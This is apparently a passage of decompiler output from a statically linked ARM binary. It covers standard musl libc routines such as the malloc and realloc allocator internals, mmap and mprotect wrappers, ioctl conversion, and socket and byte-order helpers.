        uVar6 = (0xffffffecU - param_2 & uVar14 - 1) + param_2 + 0x14;
        if (uVar6 < iVar12 + 0x10U) {
          uVar16 = 1;
          __len = uVar6;
        }
        else if ((uVar14 << 2 <= uVar6) && (uVar19 < uVar16 << 1)) {
          uVar16 = 1;
          __len = uVar6;
        }
      }
      puVar7 = (undefined4 *)mmap64((void *)0x0,__len,3,0x22,-1,0);
      iVar10 = DAT_0001db1c;
      if (puVar7 != (undefined4 *)0xffffffff) {
        *(uint *)((int)__s + 0x14) = *(uint *)((int)__s + 0x14) & 0xfff | __len & 0xfffff000;
        *(int *)(iVar10 + 0x1d900) = *(int *)(iVar10 + 0x1d900) + 1;
        iVar12 = __aeabi_uidiv(0xff0,iVar12);
        uVar6 = iVar12 - 1;
        if ((int)uVar16 <= (int)uVar6) {
          uVar6 = uVar16 - 1;
        }
        uVar6 = uVar6 & ~((int)uVar6 >> 0x1f);
LAB_0001d918:
        iVar12 = DAT_0001db20 + 0x1d92c;
        *(uint *)(iVar12 + iVar9 * 4) = *(int *)(iVar12 + iVar9 * 4) + uVar16;
        *(int *)((int)__s + 0xc) = (2 << (uVar6 & 0xff)) + -1;
        *(int *)((int)__s + 0x10) = ((2 << (uVar16 - 1 & 0xff)) - *(int *)((int)__s + 0xc)) + -1;
        bVar3 = *(byte *)(puVar7 + 1);
        *(undefined4 **)((int)__s + 8) = puVar7;
        *(byte *)(puVar7 + 1) = (byte)uVar6 & 0x1f | bVar3 & 0xe0;
        uVar4 = *(ushort *)((int)__s + 0x14);
        iVar9 = *(int *)((int)__s + 0xc);
        *puVar7 = __s;
        *(ushort *)((int)__s + 0x14) =
             (ushort)(uVar16 - 1) & 0x1f | 0x20 | (ushort)((param_1 & 0x3f) << 6) | uVar4 & 0xf000;
        *(int *)((int)__s + 0xc) = iVar9 + -1;
        queue(iVar12 + iVar17 * 4,__s);
        return 0;
      }
      memset(__s,0,0x18);
      iVar12 = DAT_0001db04 + 0x1d70c;
    }
    else {
      iVar10 = iVar12 * uVar16 + 0xc;
      iVar12 = size_to_class(iVar10);
      iVar10 = alloc_slot(iVar12,iVar10);
      if (-1 < iVar10) {
        puVar7 = (undefined4 *)
                 enframe(*(undefined4 *)(DAT_0001db2c + 0x1da0c + (iVar12 + 0xc) * 4),iVar10,
                         (uint)*(ushort *)(DAT_0001db28 + 0x1d9fc + iVar12 * 2) * 0x10 + -4,
                         *(undefined4 *)(DAT_0001db2c + 0x1da18));
        *(uint *)((int)__s + 0x14) = *(uint *)((int)__s + 0x14) & 0xfff;
        *(byte *)((int)puVar7 + -3) =
             ~((byte)~(byte)(((*(byte *)((int)puVar7 + -3) & 0x1f) << 0x1a) >> 0x18) >> 2);
        iVar12 = 0;
        puVar18 = puVar7;
        do {
          iVar12 = iVar12 + 1;
          *(undefined1 *)(puVar18 + 3) = 0;
          puVar18 = puVar18 + uVar6 * 4;
        } while (iVar12 <= (int)uVar16);
        uVar6 = uVar16 - 1;
        goto LAB_0001d918;
      }
      memset(__s,0,0x18);
      iVar12 = DAT_0001db24 + 0x1d9ec;
    }
    queue(iVar12 + 0x10,__s);
  }
  return -1;
}

// ---- __libc_malloc_impl @ 0001db34 ----

undefined4 __libc_malloc_impl(uint param_1)

{
  uint uVar1;
  int *piVar2;
  uint *__addr;
  uint uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  int iVar9;
  
  if (DAT_0001dd80 < param_1) {
    piVar2 = __errno_location();
    *piVar2 = 0xc;
    return 0;
  }
  if (DAT_0001dd84 < param_1) {
    __addr = (uint *)mmap64((void *)0x0,param_1 + 0x14,3,0x22,-1,0);
    if (__addr == (uint *)0xffffffff) {
      return 0;
    }
    wrlock();
    step_seq();
    uVar6 = __malloc_alloc_meta();
    iVar4 = DAT_0001dd94;
    if (uVar6 == 0) {
      __unlock(DAT_0001dd90 + 0x1dcbc);
      munmap(__addr,param_1 + 0x14);
      return 0;
    }
    iVar9 = 0;
    *(uint **)(uVar6 + 8) = __addr;
    *__addr = uVar6;
    *(uint *)(uVar6 + 0x14) = param_1 + 0x1013 & 0xfffff000 | 0xfe0;
    iVar5 = *(int *)(iVar4 + 0x1dcfc);
    *(undefined4 *)(uVar6 + 0x10) = 0;
    *(undefined4 *)(uVar6 + 0xc) = 0;
    *(int *)(iVar4 + 0x1dcfc) = iVar5 + 1;
    goto LAB_0001dd0c;
  }
  uVar1 = size_to_class();
  wrlock();
  iVar4 = DAT_0001dd88 + 0x1db74;
  uVar6 = *(uint *)(iVar4 + (uVar1 + 0xc) * 4);
  if ((int)uVar1 < 4 || uVar6 != 0) {
LAB_0001dc10:
    uVar7 = uVar6;
    if (uVar6 != 0) {
      uVar7 = *(uint *)(uVar6 + 0xc);
    }
  }
  else {
    uVar7 = (uint)((int)uVar1 < 0x20);
    if (uVar1 == 6) {
      uVar7 = 0;
    }
    uVar6 = uVar7;
    if (uVar7 != 0) {
      if ((uVar1 & 1) == 0) {
        uVar7 = 0;
        uVar6 = 0;
        if (*(int *)(iVar4 + (uVar1 + 0x3c) * 4) == 0) {
          uVar7 = uVar1 | 1;
          uVar6 = *(uint *)(iVar4 + (uVar7 + 0x3c) * 4);
          iVar4 = *(int *)(iVar4 + (uVar7 + 0xc) * 4);
          if ((iVar4 == 0) || ((*(int *)(iVar4 + 0xc) == 0 && (*(int *)(iVar4 + 0x10) == 0)))) {
            uVar6 = uVar6 + 3;
          }
          if (uVar6 < 0xd) {
            uVar1 = uVar7;
          }
          uVar6 = *(uint *)(DAT_0001dd8c + 0x1dc10 + (uVar1 + 0xc) * 4);
          goto LAB_0001dc10;
        }
      }
      else {
        uVar7 = 0;
        uVar6 = uVar7;
      }
    }
  }
  uVar3 = -uVar7 & uVar7;
  if (uVar3 == 0) {
    iVar9 = alloc_slot(uVar1,param_1);
    if (iVar9 < 0) {
      __unlock(DAT_0001dda0 + 0x1dd68);
      return 0;
    }
    uVar6 = *(uint *)(DAT_0001dda4 + 0x1dd7c + (uVar1 + 0xc) * 4);
  }
  else {
    *(uint *)(uVar6 + 0xc) = uVar7 - uVar3;
    iVar9 = 0x1f - LZCOUNT(-uVar3 & uVar3);
  }
LAB_0001dd0c:
  uVar8 = *(undefined4 *)(DAT_0001dd98 + 0x1dd28);
  __unlock(DAT_0001dd9c + 0x1dd24);
  uVar8 = enframe(uVar6,iVar9,param_1,uVar8);
  return uVar8;
}

// ---- __malloc_allzerop @ 0001dda8 ----

bool __malloc_allzerop(uint param_1)

{
  code *pcVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  undefined8 uVar7;
  
  if ((param_1 & 0xf) != 0) {
    pcVar1 = (code *)software_udf(0,0x1ddb4);
    (*pcVar1)();
  }
  uVar5 = (uint)*(ushort *)(param_1 - 2);
  uVar6 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (uVar5 != 0) {
      pcVar1 = (code *)software_udf(0,0x1ddd8);
      (*pcVar1)();
    }
    uVar5 = *(uint *)(param_1 - 8);
    if ((int)uVar5 < 0x10000) {
      pcVar1 = (code *)software_udf(0,0x1dde8);
      (*pcVar1)();
    }
  }
  iVar3 = uVar5 * -0x10 + -0x10;
  uVar2 = *(uint *)(param_1 + iVar3);
  if (param_1 + iVar3 != *(int *)(uVar2 + 8)) {
    pcVar1 = (code *)software_udf(0,0x1de08);
    (*pcVar1)();
  }
  if ((*(byte *)(uVar2 + 0x14) & 0x1f) < uVar6) {
    pcVar1 = (code *)software_udf(0,0x1de1c);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0xc) >> uVar6 & 1) != 0) {
    pcVar1 = (code *)software_udf(0,0x1de30);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0x10) >> uVar6 & 1) != 0) {
    pcVar1 = (code *)software_udf(0,0x1de44);
    (*pcVar1)();
  }
  if (((int *)(uVar2 & DAT_0001df50))[1] != *(int *)(DAT_0001df4c + 0x1de5c) ||
      *(int *)(uVar2 & DAT_0001df50) != *(int *)(DAT_0001df4c + 0x1de58)) {
    pcVar1 = (code *)software_udf(0,0x1de70);
    (*pcVar1)();
  }
  uVar4 = *(ushort *)(uVar2 + 0x14) >> 6 & 0x3f;
  if (uVar4 < 0x30) {
    if ((int)uVar5 < (int)(uVar6 * *(ushort *)(DAT_0001df54 + 0x1de98 + uVar4 * 2))) {
      pcVar1 = (code *)software_udf(0,0x1dea4);
      (*pcVar1)();
    }
    uVar4 = (uint)*(ushort *)(DAT_0001df58 + 0x1debc + (*(ushort *)(uVar2 + 0x14) >> 5 & 0x7e));
    if ((int)uVar5 < (int)(uVar6 * uVar4 + uVar4)) {
LAB_0001dee4:
      if (((*(uint *)(uVar2 + 0x14) & DAT_0001df50) != 0) &&
         (((*(uint *)(uVar2 + 0x14) & 0xfffff00f) >> 4) - 1 < uVar5)) {
        pcVar1 = (code *)software_udf(0,0x1df08);
        (*pcVar1)();
      }
      if (0x2f < (*(ushort *)(uVar2 + 0x14) >> 6 & 0x3f)) {
        return true;
      }
      uVar7 = get_stride();
      return (uint)uVar7 <
             (uint)*(ushort *)(DAT_0001df5c + 0x1df34 + (int)((ulonglong)uVar7 >> 0x20) * 2) << 4;
    }
  }
  else if ((*(ushort *)(uVar2 + 0x14) & 0xfc0) == 0xfc0) goto LAB_0001dee4;
  pcVar1 = (code *)software_udf(0,0x1ded0);
  (*pcVar1)();
}

// ---- realloc @ 0001df60 ----

void * realloc(void *param_1,uint param_2)

{
  code *pcVar1;
  void *pvVar2;
  int *piVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint __new_len;
  bool bVar11;
  bool bVar12;
  
  if (param_1 == (void *)0x0) {
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    return pvVar2;
  }
  if (DAT_00020d5c < param_2) {
    piVar3 = __errno_location();
    pvVar2 = (void *)0x0;
    *piVar3 = 0xc;
  }
  else {
    if (((uint)param_1 & 0xf) != 0) {
      pcVar1 = (code *)software_udf(0,0x20af0);
      (*pcVar1)();
    }
    uVar7 = (uint)*(ushort *)((int)param_1 + -2);
    uVar8 = *(byte *)((int)param_1 + -3) & 0x1f;
    if (*(char *)((int)param_1 + -4) != '\0') {
      if (uVar7 != 0) {
        pcVar1 = (code *)software_udf(0,0x209d4);
        (*pcVar1)();
      }
      uVar7 = *(uint *)((int)param_1 + -8);
      if ((int)uVar7 < 0x10000) {
        pcVar1 = (code *)software_udf(0,0x209e4);
        (*pcVar1)();
      }
    }
    iVar4 = uVar7 * -0x10 + -0x10;
    uVar10 = *(uint *)((int)param_1 + iVar4);
    if ((int)param_1 + iVar4 != *(int *)(uVar10 + 8)) {
      pcVar1 = (code *)software_udf(0,0x20a04);
      (*pcVar1)();
    }
    if ((*(byte *)(uVar10 + 0x14) & 0x1f) < uVar8) {
      pcVar1 = (code *)software_udf(0,0x20a18);
      (*pcVar1)();
    }
    if ((*(uint *)(uVar10 + 0xc) >> uVar8 & 1) != 0) {
      pcVar1 = (code *)software_udf(0,0x20a2c);
      (*pcVar1)();
    }
    if ((*(uint *)(uVar10 + 0x10) >> uVar8 & 1) != 0) {
      pcVar1 = (code *)software_udf(0,0x20a40);
      (*pcVar1)();
    }
    if (((int *)(uVar10 & DAT_00020d60))[1] != *(int *)(DAT_00020d64 + 0x20a5c) ||
        *(int *)(uVar10 & DAT_00020d60) != *(int *)(DAT_00020d64 + 0x20a58)) {
      pcVar1 = (code *)software_udf(0,0x20a70);
      (*pcVar1)();
    }
    uVar5 = *(ushort *)(uVar10 + 0x14) >> 6 & 0x3f;
    if (uVar5 < 0x30) {
      if ((int)uVar7 < (int)(uVar8 * *(ushort *)(DAT_00020d68 + 0x20a98 + uVar5 * 2))) {
        pcVar1 = (code *)software_udf(0,0x20aa4);
        (*pcVar1)();
      }
      uVar5 = (uint)*(ushort *)(DAT_00020d6c + 0x20abc + (*(ushort *)(uVar10 + 0x14) >> 5 & 0x7e));
      if ((int)(uVar8 * uVar5 + uVar5) <= (int)uVar7) {
LAB_00020ad0:
        pcVar1 = (code *)software_udf(0,0x20ad0);
        (*pcVar1)();
      }
    }
    else if ((*(ushort *)(uVar10 + 0x14) & 0xfc0) != 0xfc0) goto LAB_00020ad0;
    if (((*(uint *)(uVar10 + 0x14) & DAT_00020d60) != 0) &&
       (((*(uint *)(uVar10 + 0x14) & 0xfffff00f) >> 4) - 1 < uVar7)) {
      pcVar1 = (code *)software_udf(0,0x20b28);
      (*pcVar1)();
    }
    if (((*(byte *)(uVar10 + 0x14) & 0x1f) == 0) && ((*(uint *)(uVar10 + 0x14) & DAT_00020d60) != 0)
       ) {
      iVar4 = (*(uint *)(uVar10 + 0x14) & 0xfffff000) - 0x10;
    }
    else {
      iVar4 = (uint)*(ushort *)(DAT_00020d70 + 0x20b70 + (*(ushort *)(uVar10 + 0x14) >> 5 & 0x7e))
              << 4;
    }
    uVar7 = (uint)(*(byte *)((int)param_1 + -3) >> 5);
    iVar9 = iVar4 * (*(byte *)((int)param_1 + -3) & 0x1f) + *(int *)(uVar10 + 8) + 0x10;
    iVar6 = iVar9 + iVar4 + -4;
    if (4 < uVar7) {
      if (uVar7 != 5) {
        pcVar1 = (code *)software_udf(0,0x20ba0);
        (*pcVar1)();
      }
      uVar7 = *(uint *)(iVar6 + -4);
      if (uVar7 < 5) {
        pcVar1 = (code *)software_udf(0,0x20bb0);
        (*pcVar1)();
      }
      if (*(char *)(iVar6 + -5) != '\0') {
        pcVar1 = (code *)software_udf(0,0x20bc0);
        (*pcVar1)();
      }
    }
    uVar8 = iVar6 - (int)param_1;
    if (uVar8 < uVar7) {
      pcVar1 = (code *)software_udf(0,0x20bd0);
      (*pcVar1)();
    }
    if (*(char *)(iVar6 - uVar7) != '\0') {
      pcVar1 = (code *)software_udf(0,0x20be4);
      (*pcVar1)();
    }
    if (*(char *)(iVar9 + iVar4 + -4) != '\0') {
      pcVar1 = (code *)software_udf(0,0x20bf4);
      (*pcVar1)();
    }
    if (DAT_00020d74 <= uVar8) {
      uVar8 = DAT_00020d74;
    }
    uVar5 = *(ushort *)(uVar10 + 0x14) >> 6 & 0x3f;
    if (uVar8 < param_2) {
      bVar12 = DAT_00020d74 <= param_2;
      bVar11 = param_2 == DAT_00020d74;
      if (bVar12 && !bVar11) {
        bVar12 = 0x2e < uVar5;
        bVar11 = uVar5 == 0x2f;
      }
      if (bVar12 && !bVar11) {
        if ((*(ushort *)(uVar10 + 0x14) & 0xfc0) != 0xfc0) {
          pcVar1 = (code *)software_udf(0,0x20ca0);
          (*pcVar1)();
        }
        uVar5 = (int)param_1 + ((param_2 + 0x1013) - iVar9);
        __new_len = uVar5 & DAT_00020d60;
        uVar8 = *(uint *)(uVar10 + 0x14) & 0xfffff000;
        pvVar2 = *(void **)(uVar10 + 8);
        if (uVar8 != __new_len) {
          pvVar2 = mremap(pvVar2,uVar8,__new_len,1);
        }
        if (pvVar2 != (void *)0xffffffff) {
          *(uint *)(uVar10 + 0x14) = *(uint *)(uVar10 + 0x14) & 0xfff | uVar5 & 0xfffff000;
          *(void **)(uVar10 + 8) = pvVar2;
          param_1 = (void *)((int)param_1 + (int)pvVar2 + (0x10 - iVar9));
          *(undefined1 *)((int)pvVar2 + (__new_len - 4)) = 0;
          set_size(param_1,(int)pvVar2 + (__new_len - 4),param_2);
          return param_1;
        }
      }
    }
    else {
      uVar8 = param_2 + 3 >> 4;
      if (0x9f < param_2 + 3) {
        uVar10 = uVar8 + 1;
        uVar8 = (0x1e - LZCOUNT(uVar10)) * 4;
        if (*(ushort *)(DAT_00020d78 + (0x1e - LZCOUNT(uVar10)) * 8 + 0x20c3a) < uVar10) {
          uVar8 = uVar8 + 2;
        }
        if (*(ushort *)(DAT_00020d7c + 0x20c60 + uVar8 * 2) < uVar10) {
          uVar8 = uVar8 + 1;
        }
      }
      if ((int)uVar5 <= (int)(uVar8 + 1)) {
        set_size(param_1,iVar6,param_2);
        return param_1;
      }
    }
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    if (pvVar2 != (void *)0x0) {
      uVar7 = (int)(iVar6 - uVar7) - (int)param_1;
      if (param_2 <= uVar7) {
        uVar7 = param_2;
      }
      memcpy(pvVar2,param_1,uVar7);
      __libc_free(param_1);
    }
  }
  return pvVar2;
}

// ---- getrlimit64 @ 0001df64 ----
int getrlimit64(__rlimit_resource_t __resource,rlimit *__rlimits)

{
  int iVar1;
  int *piVar2;
  rlim_t rVar3;
  rlim_t rVar4;
  __rlimit_resource_t local_20;
  rlimit *local_1c;
  
  software_interrupt(0);
  local_20 = __resource;
  local_1c = __rlimits;
  iVar1 = __syscall_ret(0,__resource,0,__rlimits);
  if (iVar1 != 0) {
    piVar2 = __errno_location();
    if (*piVar2 != 0x26) {
      return iVar1;
    }
    software_interrupt(0);
    iVar1 = __syscall_ret(__resource,&local_20);
    if (iVar1 < 0) {
      return -1;
    }
    if (local_20 == ~RLIMIT_CPU) {
      rVar3 = 0xffffffff;
    }
    else {
      rVar3 = 0;
    }
    if (local_1c == (rlimit *)0xffffffff) {
      rVar4 = 0xffffffff;
    }
    else {
      rVar4 = 0;
    }
    __rlimits[1].rlim_cur = (rlim_t)local_1c;
    __rlimits[1].rlim_max = rVar4;
    __rlimits->rlim_cur = local_20;
    __rlimits->rlim_max = rVar3;
    if (rVar4 == 0xffffffff && local_1c == (rlimit *)0xffffffff) {
      __rlimits[1].rlim_cur = 0xffffffff;
      __rlimits[1].rlim_max = 0xffffffff;
    }
  }
  return 0;
}

// ---- convert_ioctl_struct @ 0001e024 ----

void convert_ioctl_struct(int param_1,int param_2,int param_3,uint param_4)

{
  byte bVar1;
  void *pvVar2;
  void *pvVar3;
  int *__src;
  int iVar4;
  size_t __n;
  void *__src_00;
  int iVar5;
  uint uVar6;
  byte *local_48;
  int local_34;
  int local_30;
  int local_2c;
  
  while( true ) {
    bVar1 = *(byte *)(param_1 + 8);
    if ((*(byte *)(param_1 + 9) & param_4) == 0) {
      return;
    }
    if (bVar1 != 0) break;
    convert_ioctl_struct(param_1 + 0x14,param_2,param_3,param_4);
    convert_ioctl_struct(param_1 + 0x28,param_2 + 4,param_3 + 8,param_4);
    param_1 = param_1 + 0x3c;
    param_2 = param_2 + 0x44;
    param_3 = param_3 + 0x48;
  }
  iVar4 = 0;
  iVar5 = 0;
  local_48 = (byte *)(param_1 + 0xc);
  while( true ) {
    __src_00 = (void *)(param_3 + iVar5);
    pvVar2 = (void *)(param_2 + iVar4);
    if ((int)(uint)*(byte *)(param_1 + 0xb) <= (int)(local_48 + (-0xc - param_1))) break;
    uVar6 = (uint)*local_48;
    pvVar3 = pvVar2;
    if (param_4 != 1) {
      pvVar3 = __src_00;
      __src_00 = pvVar2;
    }
    memcpy(pvVar3,__src_00,uVar6 - iVar4);
    iVar5 = iVar5 + (uVar6 - iVar4);
    iVar5 = (-iVar5 & 7U) + iVar5;
    pvVar2 = (void *)(param_3 + iVar5);
    if (param_4 == 1) {
      memcpy(&local_30,pvVar2,8);
      __n = 4;
      pvVar2 = (void *)(param_2 + uVar6);
      __src = &local_34;
    }
    else {
      memcpy(&local_34,(void *)(param_2 + uVar6),4);
      local_30 = local_34;
      local_2c = local_34 >> 0x1f;
      __n = 8;
      __src = &local_30;
    }
    local_34 = local_30;
    memcpy(pvVar2,__src,__n);
    iVar5 = iVar5 + 8;
    iVar4 = uVar6 + 4;
    local_48 = local_48 + 1;
  }
  pvVar3 = __src_00;
  if (param_4 == 1) {
    pvVar3 = pvVar2;
    pvVar2 = __src_00;
  }
  memcpy(pvVar3,pvVar2,(uint)bVar1 - iVar4);
  return;
}

// ---- ioctl @ 0001e1c8 ----

int ioctl(int __fd,ulong __request,...)

{
  ulong extraout_r1;
  undefined4 in_r2;
  ulong uVar1;
  int iVar2;
  undefined1 auStack_128 [256];
  
  software_interrupt(0);
  uVar1 = __request;
  if (__request != 0) {
    uVar1 = 1;
  }
  if (__fd != -0x19) {
    uVar1 = 0;
  }
  if (uVar1 != 0) {
    iVar2 = 0;
    do {
      if (*(ulong *)(iVar2 * 0x14 + DAT_0001e2a8 + 0x1e224) == __request) {
        iVar2 = DAT_0001e2a8 + 0x1e224 + iVar2 * 0x14;
        convert_ioctl_struct(iVar2,auStack_128,in_r2,1);
        __request = *(ulong *)(iVar2 + 4);
        software_interrupt(0);
        if (-1 < __fd) {
          convert_ioctl_struct(iVar2,auStack_128,in_r2,2);
          __request = extraout_r1;
        }
        goto LAB_0001e240;
      }
      iVar2 = iVar2 + 1;
    } while (iVar2 != 0x14);
    __fd = -0x19;
  }
LAB_0001e240:
  iVar2 = __syscall_ret(__fd,__request);
  return iVar2;
}

// ---- madvise @ 0001e2ac ----

int madvise(void *__addr,size_t __len,int __advice)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- dummy @ 0001e2c0 ----

void dummy(void)

{
  return;
}

// ---- mmap64 @ 0001e2c4 ----
void * mmap64(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off64_t __offset)

{
  int *piVar1;
  void *pvVar2;
  int iVar3;
  
  if ((__offset & 0xfffU) == 0 && (__offset & 0xfffff00000000000U) == 0) {
    if (__len < 0x7fffffff) {
      if ((__flags & 0x10U) != 0) {
        dummy();
      }
      software_interrupt(0);
      pvVar2 = (void *)__syscall_ret(__addr,__len,__prot,__flags);
      return pvVar2;
    }
    piVar1 = __errno_location();
    iVar3 = 0xc;
  }
  else {
    piVar1 = __errno_location();
    iVar3 = 0x16;
  }
  *piVar1 = iVar3;
  return (void *)0xffffffff;
}

// ---- mprotect @ 0001e374 ----

int mprotect(void *__addr,size_t __len,int __prot)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  
  uVar1 = -*(int *)(DAT_0001e3b4 + 0x1e3a4);
  uVar2 = (uint)__addr & uVar1;
  software_interrupt(0);
  iVar3 = __syscall_ret(uVar2,((int)__addr + *(int *)(DAT_0001e3b4 + 0x1e3a4) + -1 + __len & uVar1)
                              - uVar2);
  return iVar3;
}

// ---- munmap @ 0001e3b8 ----

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  
  dummy();
  software_interrupt(0);
  iVar1 = __syscall_ret(__addr,__len);
  return iVar1;
}

// ---- bind @ 0001e3e0 ----

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- connect @ 0001e404 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  __syscall_cp(DAT_0001e438,__fd,__addr,__len,0,0,0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- getsockname @ 0001e43c ----

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- getsockopt @ 0001e460 ----
int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
  int iVar1;
  undefined1 local_28 [12];
  
  software_interrupt(0);
  if ((__fd == -0x5c) && (__level == 1)) {
    if (__optname < 0x41) {
      if (0x3e < __optname) {
        if (__optname == 0x3f) {
          __optname = 0x1d;
        }
        else {
          __optname = 0x23;
        }
        software_interrupt(0);
      }
    }
    else {
      __optval = (void *)(__optname + -0x42);
      if (__optval < (undefined1 *)0x2) {
        if (*__optlen < 0x10) {
          iVar1 = __syscall_ret(0xffffffea);
          return iVar1;
        }
        if (__optname == 0x42) {
          __optname = 0x14;
        }
        else {
          __optname = 0x15;
        }
        __optval = local_28;
        software_interrupt(0);
      }
    }
  }
  iVar1 = __syscall_ret(__fd,__level,__optname,__optval);
  return iVar1;
}

// ---- htonl @ 0001e548 ----

uint32_t htonl(uint32_t __hostlong)

{
  return __hostlong << 0x18 | __hostlong >> 0x18 | __hostlong >> 8 & 0xff00 |
         (__hostlong & 0xff00) << 8;
}

// ---- htons @ 0001e56c ----

uint16_t htons(uint16_t __hostshort)

{
  return __hostshort >> 8 | __hostshort << 8;
}

// ---- inet_addr @ 0001e580 ----

in_addr_t inet_addr(char *__cp)

{
  int iVar1;
  in_addr_t in_r1;
  in_addr local_c [2];
  
  local_c[0].s_addr = in_r1;
  iVar1 = inet_aton(__cp,local_c);
  if (iVar1 == 0) {
    local_c[0].s_addr = 0xffffffff;
  }
  return local_c[0].s_addr;
}

// ---- inet_aton @ 0001e5a0 ----

int inet_aton(char *__cp,in_addr *__inp)

{
  byte bVar1;
  ulong uVar2;
  undefined1 *puVar3;
  ulong *puVar4;
  int iVar5;
  byte *local_34;
  uint local_30 [5];
  
  memset(local_30,0,0x10);
  iVar5 = 0;
  puVar4 = local_30;
  while( true ) {
    uVar2 = strtoul(__cp,(char **)&local_34,0);
    *puVar4 = uVar2;
    if (local_34 == (byte *)__cp) {
      return 0;
    }
    bVar1 = *local_34;
    if (bVar1 != 0 && bVar1 != 0x2e) {
      return 0;
    }
    if (9 < (byte)*__cp - 0x30) {
      return 0;
    }
    if (bVar1 == 0) break;
    iVar5 = iVar5 + 1;
    __cp = (char *)(local_34 + 1);
    puVar4 = puVar4 + 1;
    if (iVar5 == 4) {
      return 0;
    }
  }
  if (iVar5 == 1) {
LAB_0001e664:
    local_30[2] = local_30[1] & 0xffff;
    local_30[1] = local_30[1] >> 0x10;
  }
  else if (iVar5 != 2) {
    if (iVar5 != 0) goto LAB_0001e690;
    local_30[1] = local_30[0] & 0xffffff;
    local_30[0] = local_30[0] >> 0x18;
    goto LAB_0001e664;
  }
  local_30[3] = local_30[2] & 0xff;
  local_30[2] = local_30[2] >> 8;
LAB_0001e690:
  puVar3 = (undefined1 *)((int)&__inp[-1].s_addr + 3);
  puVar4 = local_30;
  do {
    if (0xff < *puVar4) {
      return 0;
    }
    puVar3 = puVar3 + 1;
    *puVar3 = (char)*puVar4;
    puVar4 = puVar4 + 1;
  } while (puVar3 != (undefined1 *)((int)&__inp->s_addr + 3));
  return 1;
}

// ---- listen @ 0001e6b8 ----

int listen(int __fd,int __n)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- ntohl @ 0001e6dc ----

uint32_t ntohl(uint32_t __netlong)

{
  return __netlong << 0x18 | __netlong >> 0x18 | __netlong >> 8 & 0xff00 | (__netlong & 0xff00) << 8
  ;
}

// ---- ntohs @ 0001e700 ----

uint16_t ntohs(uint16_t __netshort)

{
  return __netshort >> 8 | __netshort << 8;
}

// ---- recv @ 0001e714 ----

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = recvfrom(__fd,__buf,__n,__flags,(sockaddr *)0x0,(socklen_t *)0x0);
  return sVar1;
}

// ---- recvfrom @ 0001e730 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  __syscall_cp(0x124,__fd,__buf,__n,__flags,__addr,__addr_len,__flags);
  sVar1 = __syscall_ret();
  return sVar1;
}

// ---- send @ 0001e764 ----

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = sendto(__fd,__buf,__n,__flags,(sockaddr *)0x0,0);
  return sVar1;
}

// ---- sendto @ 0001e780 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  __syscall_cp(DAT_0001e7b4,__fd,__buf,__n,__flags,__addr,__addr_len,__flags);
  sVar1 = __syscall_ret();
  return sVar1;
}

// ---- setsockopt @ 0001e7b8 ----

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint *puVar4;
  uint local_28;
  uint local_24;
  int iStack_20;
  
  software_interrupt(0);
  uVar1 = __fd;
  uVar2 = __level;
  iVar3 = __optname;
  puVar4 = (uint *)__optval;
  local_28 = __fd;
  local_24 = __level;
  if ((__fd != -0x5c) || (__level != 1)) goto LAB_0001e890;
  if (__optname < 0x41) {
    if (__optname < 0x3f) goto LAB_0001e890;
    if (__optname == 0x3f) {
      iVar3 = 0x1d;
    }
    else {
      iVar3 = 0x23;
    }
  }
  else {
    puVar4 = (uint *)(__optname + -0x42);
    if ((uint *)0x1 < puVar4) goto LAB_0001e890;
    if (__optlen < 0x10) {
      uVar1 = 0xffffffea;
      goto LAB_0001e890;
    }
    uVar1 = *__optval;
    iVar3 = *(int *)((int)__optval + 4) + (uint)(0x7fffffff < uVar1);
    if (iVar3 != 0) {
      uVar1 = 0xffffffa1;
    }
    uVar2 = *(uint *)((int)__optval + 8);
    puVar4 = *(uint **)((int)__optval + 0xc);
    if (iVar3 != 0) goto LAB_0001e890;
    if (__optname == 0x42) {
      iVar3 = 0x14;
    }
    else {
      iVar3 = 0x15;
    }
    if ((int)puVar4 + (uint)(0x7fffffff < uVar2) != 0) {
      uVar2 = 0x7fffffff - ((int)puVar4 >> 0x1f);
    }
    __level = 1;
    __optval = &local_28;
    local_28 = uVar1;
    local_24 = uVar2;
  }
  software_interrupt(0);
  uVar1 = __fd;
  uVar2 = __level;
  puVar4 = (uint *)__optval;
LAB_0001e890:
  iStack_20 = __optname;
  iVar3 = __syscall_ret(uVar1,uVar2,iVar3,puVar4);
  return iVar3;
}

// ---- socket @ 0001e8a0 ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  uint uVar2;
  
  software_interrupt(0);
  uVar2 = __type;
  if ((__domain == -0x16 || __domain == -0x5d) &&
